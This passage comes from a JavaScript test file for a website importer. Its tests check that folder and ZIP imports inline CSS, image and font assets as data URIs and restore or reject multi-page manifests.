  const image = new FakeImportElement("img", { src: "images/content.png", alt: "Folder content" });
  const fakeDocument = new FakeImportDocument();
  fakeDocument.querySelectorAll = selector => {
    if (selector === "style") return [];
    if (selector === 'link[rel~="stylesheet"]') return [link];
    return [];
  };
  fakeDocument.body.querySelectorAll = selector => selector === "*" ? [image] : [];
  Object.defineProperty(fakeDocument.body, "innerHTML", {
    configurable: true,
    get: () => '<main><img src="' + image.getAttribute("src") + '" alt="Folder content"></main>'
  });
  class Parser { parseFromString() { return fakeDocument; } }

  const result = await prepareWebsiteFolderImport([
    fakeFolderFile("site/index.html", '<html><head><link rel="stylesheet" href="css/site.css"></head><body><img src="images/content.png"></body></html>'),
    fakeFolderFile("site/css/site.css", '@import "../themes/colors.css"; .hero{background:url("../images/hero.webp")}'),
    fakeFolderFile("site/themes/colors.css", '.brand{src:url("../fonts/brand.woff2")}'),
    fakeFolderFile("site/images/content.png", new Uint8Array([1, 2, 3])),
    fakeFolderFile("site/images/hero.webp", new Uint8Array([4, 5, 6])),
    fakeFolderFile("site/fonts/brand.woff2", new Uint8Array([7, 8, 9]))
  ], {
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });

  assert.equal(link.removed, true);
  assert.match(image.getAttribute("src"), /^data:image\/png;base64,/);
  assert.match(result.css, /data:image\/webp;base64,/);
  assert.match(result.css, /data:font\/woff2;base64,/);
  assert.equal(result.importedAssetCount, 3);
  assert.deepEqual(result.mediaAssets.map(asset => asset.name).sort(), ["brand.woff2", "content.png", "hero.webp"]);
  assert.deepEqual(result.mediaAssets.map(asset => asset.type).sort(), ["font", "image", "image"]);
  assert.equal(result.warnings.some(warning => warning.includes("missing") || warning.includes("unsupported")), false);
});


test("ACU multi-page ZIP manifest restores matching pages while generic multi-HTML ZIPs stay rejected", async () => {
  const pages = [
    { slug: "index", title: "Home", content: '<h1>Home imported</h1><img src="data:image/png;base64,AQID" alt="home">' },
    { slug: "about", title: "About", content: '<h1>About imported</h1><p>About content</p>' }
  ];
  const manifest = JSON.stringify(pages).replace(/</g, "\\u003c");
  const html = '<!doctype html><html><head><title>ACU Round Trip</title></head><body><main id="main-content"><h1>Home</h1></main><script type="application/json" id="acu-offline-pages">' + manifest + '</script></body></html>';
  class Parser { parseFromString() { return new FakeImportDocument(); } }
  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({ "index.html": html, "about.html": "<html><body>About file</body></html>" }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(result.pages.length, 2);
  assert.deepEqual(result.pages.map(page => page.slug), ["index", "about"]);
  assert.deepEqual(result.pages.map(page => page.title), ["Home", "About"]);
  assert.match(result.pages[0].html, /Imported/);
  assert.match(result.pages[1].html, /Imported/);
  assert.ok(result.warnings.some(warning => warning.includes("multi-page structure was restored")));

  await assert.rejects(
    () => prepareWebsiteZipImport(new Blob(["fake zip"]), {
      JSZip: makeFakeZip({ "index.html": "<html></html>", "about.html": "<html></html>" }),
      DOMParserCtor: Parser
    }),
    /valid AI Creation Universe multi-page manifest/i
  );
});

test("ACU multi-page ZIP manifest rejects path mismatches and duplicate slugs", async () => {
  const duplicate = JSON.stringify([
    { slug: "index", title: "Home", content: "<h1>Home</h1>" },
    { slug: "index", title: "Duplicate", content: "<h1>Duplicate</h1>" }
  ]);
  const html = '<script id="acu-offline-pages" type="application/json">' + duplicate + '</script>';
  class Parser { parseFromString() { return new FakeImportDocument(); } }
  await assert.rejects(
    () => prepareWebsiteZipImport(new Blob(["fake zip"]), {
      JSZip: makeFakeZip({ "index.html": html, "about.html": "<html></html>" }),
      DOMParserCtor: Parser
    }),
    /manifest is invalid/i
  );
});
